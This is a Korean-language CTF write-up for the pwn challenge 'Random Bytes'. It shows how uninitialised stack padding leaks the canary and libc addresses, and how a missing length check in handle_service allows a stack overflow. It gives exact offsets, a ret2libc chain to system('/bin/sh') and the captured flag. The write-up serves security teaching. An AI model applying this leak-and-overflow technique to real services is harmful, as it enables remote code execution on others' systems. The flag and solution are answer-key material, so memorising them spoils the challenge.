# Random Bytes (Pwn, 270, id=94)

- 접속: `nc ctf.schlisa.org 32534`
- 결과: **solved** — `LISATHON{p4dd1ng_th4t_w4s_n3v3r_r4nd0m}`

## 원리 (미초기화 스택 패딩 → canary/libc 유출 → `handle_service` 스택 오버플로 → ret2libc)

### 1) 미초기화 패딩

`send_encrypted()` 는 MTProto 2.0 의 랜덤 패딩을 이렇게 만든다:

```c
void append_padding(void *dst, size_t len) {
    char src[1032];          /* uninitialised */
    memcpy(dst, src, len);   /* <- leak */
}
...
int v10 = -(int)body_len & 0xf;  if (v10 <= 0xb) v10 += 0x10;
long v5  = ((int)rand() % 0x3c) * 0x10 + v10;    /* 12..971 */
append_padding(body_len + 0x370a0, v5);
```

복호화하면 패딩이 그대로 나온다. 같은 프로세스에서 반복하면 `src` 위치의 스택 내용이 고정이므로
prefix 가 일정하다. 로컬/원격 모두에서 확인된 안정 오프셋:

| pad offset | 내용 |
|---|---|
| `0x18` | 스택 canary (low byte `00`) |
| `0x40` | `libc + 0x19b4e0` |
| `0x120`, `0x1d0` | `libc + 0x19847e` (교차 검증용) |
| `0xae`~ | `tgdc`(PIE) 코드/데이터 포인터 |

두 오프셋에서 계산한 libc base 가 일치하고 페이지 정렬되므로 신뢰할 수 있다.

### 2) `handle_service` 의 길이 검사 누락

```c
v1 = *(u32 *)&pt[0x1c];                   /* 복호문의 길이 필드 */
if (4 <= v1 && v1 <= a0 - 0x20) {         /* a0 = 복호화된 전체 길이 */
    memcpy(rsp + 0x20, &pt[0x20], v1);    /* 고정 0x1000 버퍼 */
```

검사는 "복호문 크기"만 볼 뿐 스택 버퍼(0x1000) 상한을 보지 않는다. body 를 길게 보내면
`rsp+0x20` 부터 복사되어 canary(`rsp+0x1028`)와 저장 레지스터, 반환 주소(`rsp+0x1058`)를 덮는다.

프레임(디스어셈블리):

```
sub rsp,0x1038
mov rax, fs:[0x28] ; mov [rsp+0x1028], rax     ; canary
...
lea rdi,[rsp+0x20] ; call memcpy               ; buffer = rsp+0x20
...
add rsp,0x1038 ; mov rdi,rbx ; pop rbx/rbp/r12/r13 ; jmp free
```

따라서 buffer 기준 오프셋: canary `0x1008`, rbx `0x1018`(free 에 전달 → 0 으로 두어 `free(NULL)`),
반환 주소 `0x1038`. `jmp free` 의 ret 이 우리 체인으로 넘어간다.

### 3) 체인

```
pop rdi ; ret      -> libc + 0x197031 ("/bin/sh")
ret                -> libc + 0x277e6   (16바이트 정렬)
system             -> libc + 0x4c490
```

`--inetd`(원격은 socat EXEC) 모드에서 stdin/stdout 이 소켓이므로 셸이 그대로 연결된다.
이어서 `cat /opt/tg/flag.txt`.

## 재현

```bash
./verify.sh          # docker --inetd 로 로컬 재현 (번들 libc) → PASS
python3 solve.py     # 라이브 세션에서 leak + overflow + 셸
```

한 세션 안에서 leak 과 공격을 모두 수행해야 한다(원격은 연결마다 새 프로세스 → canary/ASLR 상이).
`dc_public.pem`, `dc_key.pem`, 번들 libc 는 핸드아웃 그대로 사용.

## 메모

- libc 오프셋(`system 0x4c490`, `/bin/sh 0x197031`, `pop rdi 0x277e5`)은 핸드아웃 `libc.so.6` 기준.
- 패딩 최대 971바이트라 반환 주소(프레임 +0x418)까지는 닿지 않지만, canary 와 라이브러리
  포인터는 충분히 새어 나온다. 이 두 가지가 오버플로 익스플로잇의 전제를 완성한다.
- `verify.sh` 는 저장소 전체를 마운트하지 않고 `files/` 만 마운트한다(`TGDC_KEY` 경로 일치).
